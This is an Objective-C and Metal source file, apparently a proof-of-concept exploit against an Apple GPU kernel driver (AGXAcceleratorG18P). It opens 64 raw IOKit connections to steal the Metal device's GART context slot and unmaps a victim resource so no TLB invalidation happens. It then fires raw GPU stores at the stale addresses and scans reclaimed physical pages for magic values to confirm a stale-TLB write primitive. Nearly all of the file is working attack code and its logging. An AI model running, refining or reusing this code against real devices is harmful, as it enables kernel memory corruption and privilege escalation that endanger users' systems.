#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#import <objc/runtime.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <dispatch/dispatch.h>
#include <mach/mach.h>

// ===== Combined one-shot: 64-conn steal + stale-TLB write attempts with physical readback =====
// Setup: the default Metal device's own GART gets its context slot stolen by 63 raw connections
// filling slots 1..63 and a 64th raw connection triggering the steal scan. The Metal GART is the
// victim (m_contextID -> -1, SPTM context_id -> 0xffff). We never resubmit sel 25 on it.
// Then, on the SAME Metal GART's own queue (legal: Metal commit is not a raw sel 25 resubmit),
// we unmap a mapped resource (sel 9 -> unmapFromThisGart with ctx==-1 => no CPU TLBI) and
// immediately attempt raw GPU stores to the old VA from several variants, each with a unique
// variant id, target page and magic. Physical readback of reclaimed allocations is the only judge.

static io_connect_t conns[64];
static uint64_t qids[64];
static uint32_t ridsA[64], ridsB[64];
static uint64_t vasA[64], vasB[64];

static void logline(FILE* lf, const char* fmt, ...) {
    char buf[1024]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static kern_return_t setupConn(int i, io_service_t svc) {
    io_connect_t c = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &c);
    if (kr != KERN_SUCCESS) return kr;
    conns[i] = c;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    uint64_t qid = *(uint64_t*)qOut; qids[i] = qid;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {qid, nqId};
    IOConnectCallMethod(c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    vasA[i] = *(uint64_t*)oA; ridsA[i] = *(uint32_t*)(oA + 12);
    vasB[i] = *(uint64_t*)oB; ridsB[i] = *(uint32_t*)(oB + 12);
    return kr;
}

static kern_return_t submitOnce(int i, const uint8_t* compA, uint32_t lenA, uint32_t segStart, uint32_t segEnd, uint64_t* statusOut) {
    uint64_t vaA = vasA[i], vaB = vasB[i];
    memset((void*)vaA, 0, 0x4000); memset((void*)vaB, 0, 0x400);
    memcpy((void*)vaA, compA, lenA);
    uint8_t* b = (uint8_t*)vaB;
    *(uint32_t*)(b + 8) = 1; *(uint32_t*)(b + 12) = 0x80000000;
    *(uint32_t*)(b + 0x18) = segStart; *(uint32_t*)(b + 0x1c) = segEnd;
    uint8_t rec[0x40] = {0}; *(uint32_t*)rec = ridsA[i]; *(uint32_t*)(rec + 4) = ridsB[i];
    uint64_t si[4] = {qids[i], 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    kern_return_t kr = IOConnectCallMethod(conns[i], 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    *statusOut = so[0];
    usleep(80 * 1000);
    return kr;
}

static kern_return_t makeResource(io_connect_t c, uint64_t size, uint64_t* outVA, uint64_t* outCPU, uint32_t* outRid) {
    uint8_t rIn[0x68] = {0};
    const uint8_t baseBytes[] = {0x00,0,0,0,0,0,0,0,1,0,1,0,1,0,0,0,1,1,0,1,0x30,0x04};
    memcpy(rIn, baseBytes, sizeof(baseBytes));
    *(uint64_t*)(rIn + 0x38) = size; *(uint64_t*)(rIn + 0x40) = size; *(uint64_t*)(rIn + 0x48) = size;
    uint8_t rOut[0x200] = {0}; size_t rOutSz = 0x200;
    kern_return_t kr = IOConnectCallMethod(c, 8, NULL, 0, rIn, 0x68, NULL, NULL, rOut, &rOutSz);
    if (kr != KERN_SUCCESS) return kr;
    *outVA = *(uint64_t*)rOut; *outCPU = *(uint64_t*)(rOut + 0x08); *outRid = *(uint32_t*)(rOut + 0x24);
    return kr;
}
static kern_return_t delResource(io_connect_t c, uint32_t rid) {
    uint64_t din[1] = { rid };
    return IOConnectCallMethod(c, 9, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
}

// Metal helpers on the default device (its own GART)
static NSString* kMSL = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void raw_store(const device uint64_t* addrs [[buffer(0)]], constant uint32_t& base [[buffer(1)]], constant uint32_t& count [[buffer(2)]], uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, base + tid, memory_order_relaxed);
}
kernel void raw_load(const device uint64_t* addrs [[buffer(0)]], constant uint32_t& count [[buffer(2)]], device uint32_t* out [[buffer(3)]], uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    out[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}
)MSL";

static int runStore(id<MTLCommandQueue> q, id<MTLComputePipelineState> pStore, id<MTLBuffer> ab, id<MTLBuffer> outB, id<MTLResidencySet> rsDummy,
                    uint64_t va, uint32_t magic, uint32_t timeoutMs) {
    ((uint64_t*)ab.contents)[0] = va;
    uint32_t cnt = 1, base = magic;
    id<MTLCommandBuffer> cb = [q commandBuffer];
    [cb useResidencySet:rsDummy];
    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
    [e setComputePipelineState:pStore];
    [e setBuffer:ab offset:0 atIndex:0];
    [e setBytes:&base length:4 atIndex:1];
    [e setBytes:&cnt length:4 atIndex:2];
    [e dispatchThreads:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [e endEncoding];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> b){ (void)b; dispatch_semaphore_signal(sem); }];
    [cb commit];
    long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutMs*NSEC_PER_MSEC));
    if (w != 0) return -1;
    return (cb.status == MTLCommandBufferStatusCompleted) ? 1 : 0;
}

int main() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    FILE* lf = fopen([[docs stringByAppendingPathComponent:@"steal_tlb.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    uint32_t lenA = (uint32_t)dA.length;
    logline(lf, "STEAL_TLB_V3 begin compA_len=%u\n", lenA);

    // Build Metal infrastructure FIRST (before filling pool) so its device/queue exist and can be victim.
    id<MTLDevice> mdev = MTLCreateSystemDefaultDevice();
    id<MTLCommandQueue> mq = [mdev newCommandQueue];
    NSError* err = nil;
    id<MTLLibrary> lib = [mdev newLibraryWithSource:kMSL options:nil error:&err];
    id<MTLComputePipelineState> pStore = [mdev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"raw_store"] error:&err];
    id<MTLComputePipelineState> pLoad = [mdev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"raw_load"] error:&err];
    id<MTLBuffer> ab = [mdev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    id<MTLBuffer> outB = [mdev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    id<MTLBuffer> dummy = [mdev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
    MTLResidencySetDescriptor* rd = [MTLResidencySetDescriptor new]; rd.initialCapacity = 1;
    id<MTLResidencySet> rsDummy = [mdev newResidencySetWithDescriptor:rd error:nil];
    [rsDummy addAllocation:dummy]; [rsDummy commit];

    // Find Metal's own conn and GART via _deviceRef ivar.
    Ivar iv = NULL;
    for (Class c = object_getClass(mdev); c && !iv; c = class_getSuperclass(c))
        iv = class_getInstanceVariable(c, "_deviceRef");
    void* devRef = iv ? *(void**)((char*)(__bridge void*)mdev + ivar_getOffset(iv)) : NULL;
    io_connect_t metalConn = devRef ? *(io_connect_t*)((char*)devRef + 0x14) : 0;
    logline(lf, "metal devRef=%p metalConn=%#x\n", devRef, metalConn);

    // Pre-allocate a victim resource on the Metal GART (sel 8 on Metal's own conn), warm with a known pattern.
    uint64_t victimVA = 0, victimCPU = 0; uint32_t victimRid = 0;
    kern_return_t krv = metalConn ? makeResource(metalConn, 0x10000, &victimVA, &victimCPU, &victimRid) : -1;
    logline(lf, "victim metal sel8 kr=%#x VA=%#llx CPU=%#llx rid=%u\n", krv, (unsigned long long)victimVA, (unsigned long long)victimCPU, victimRid);
    if (krv == KERN_SUCCESS && victimCPU) {
        volatile uint32_t* p = (volatile uint32_t*)victimCPU;
        for (int pg=0; pg<4; pg++) p[pg*4096] = 0xA1B20000u + pg;
    }
    // Warm the GART TLB for victim VA using the Metal queue (raw store, no binding).
    if (krv == KERN_SUCCESS) {
        int w = runStore(mq, pStore, ab, outB, rsDummy, victimVA, 0xA1B20000u, 300);
        logline(lf, "victim warm store w=%d cpu0=%08x\n", w, victimCPU ? *(volatile uint32_t*)victimCPU : 0);
    }

    // Now fill pool with 64 raw connections (63 slots + 64th steal). Metal GART is the victim whose
    // slot is expected stolen (it holds a slot from warm store above; steal scan takes refcount==0 slot 1).
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    int opened = 0, status0 = 0, nonzero = 0;
    for (int i = 0; i < 64; i++) {
        if (setupConn(i, svc) != KERN_SUCCESS) { logline(lf, "idx %2d OPEN_FAIL\n", i); break; }
        opened++;
        uint64_t st = 0;
        submitOnce(i, pA, lenA, 0xac, 0x404, &st);
        if (st == 0) status0++; else nonzero++;
    }
    logline(lf, "STEAL_TRIGGER done opened=%d status0=%d nonzero=%d\n", opened, status0, nonzero);

    // Now unmap victim resource via sel 9 on Metal conn (m_contextID should be -1 => no CPU TLBI).
    kern_return_t kr9 = delResource(metalConn, victimRid);
    logline(lf, "victim sel9 kr=%#x (unmap while ctx=-1)\n", kr9);

    // Reclaim physical pages with fresh resources on a DIFFERENT raw connection? Better: allocate fresh
    // MTLBuffers on the Metal device and fill with canaries; then raw-store old VA from the Metal queue
    // (same GART). If stale TLB survived, the store should land on the reclaimed physical page.
    // Variant table: each variant has unique target page, magic.
    uint64_t tgt[4] = { victimVA, victimVA+16384, victimVA+32768, victimVA+49152 };
    uint32_t magic[4] = { 0xD0010001u, 0xD0020002u, 0xD0030003u, 0xD0040004u };
    id<MTLBuffer> reclaim[8]; for (int i=0;i<8;i++) reclaim[i] = [mdev newBufferWithLength:0x10000 options:MTLResourceStorageModeShared];
    for (int i=0;i<8;i++) { volatile uint32_t* p=(volatile uint32_t*)reclaim[i].contents; for (int pg=0;pg<4;pg++) p[pg*4096]=0xC0C00000u | (i<<8) | pg; }

    // Fire variants: store magic to each old VA from Metal queue (same GART).
    for (int v=0; v<4; v++) {
        int w = runStore(mq, pStore, ab, outB, rsDummy, tgt[v], magic[v], 300);
        logline(lf, "variant %d target=%#llx magic=%#x store_result=%d\n", v, (unsigned long long)tgt[v], magic[v], w);
    }
    // Physical readback: scan reclaim MTLBuffers for our magics.
    int hits[4] = {0,0,0,0};
    for (int i=0;i<8;i++) {
        volatile uint32_t* p=(volatile uint32_t*)reclaim[i].contents;
        for (int pg=0;pg<4;pg++) {
            uint32_t val = p[pg*4096];
            for (int v=0;v<4;v++) if (val == magic[v]) { hits[v]++; logline(lf, "HIT variant=%d reclaim=%d page=%d val=%#x\n", v, i, pg, val); }
        }
    }
    logline(lf, "PHYS_READBACK hits=%d %d %d %d\n", hits[0],hits[1],hits[2],hits[3]);

    // Also probe whether old VA still reads anything (raw load via same Metal queue).
    uint32_t vals[4] = {0,0,0,0};
    for (int v=0;v<4;v++) {
        ((uint64_t*)ab.contents)[0] = tgt[v]; uint32_t cnt=1; memset(outB.contents,0,4);
        id<MTLCommandBuffer> cb=[mq commandBuffer]; [cb useResidencySet:rsDummy];
        id<MTLComputeCommandEncoder> e=[cb computeCommandEncoder];
        [e setComputePipelineState:pLoad]; [e setBuffer:ab offset:0 atIndex:0];
        [e setBytes:&cnt length:4 atIndex:2]; [e setBuffer:outB offset:0 atIndex:3];
        [e dispatchThreads:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
        [e endEncoding];
        dispatch_semaphore_t sem=dispatch_semaphore_create(0);
        [cb addCompletedHandler:^(id<MTLCommandBuffer> b){ (void)b; dispatch_semaphore_signal(sem); }];
        [cb commit];
        dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 300*NSEC_PER_MSEC));
        vals[v]=*(uint32_t*)outB.contents;
    }
    logline(lf, "OLD_VA_LOAD vals=%08x %08x %08x %08x\n", vals[0],vals[1],vals[2],vals[3]);

    logline(lf, "STEAL_TLB_V3 done\n");
    for (int i=0;i<64;i++) if (conns[i]) IOServiceClose(conns[i]);
    fclose(lf);
    return 0;
}
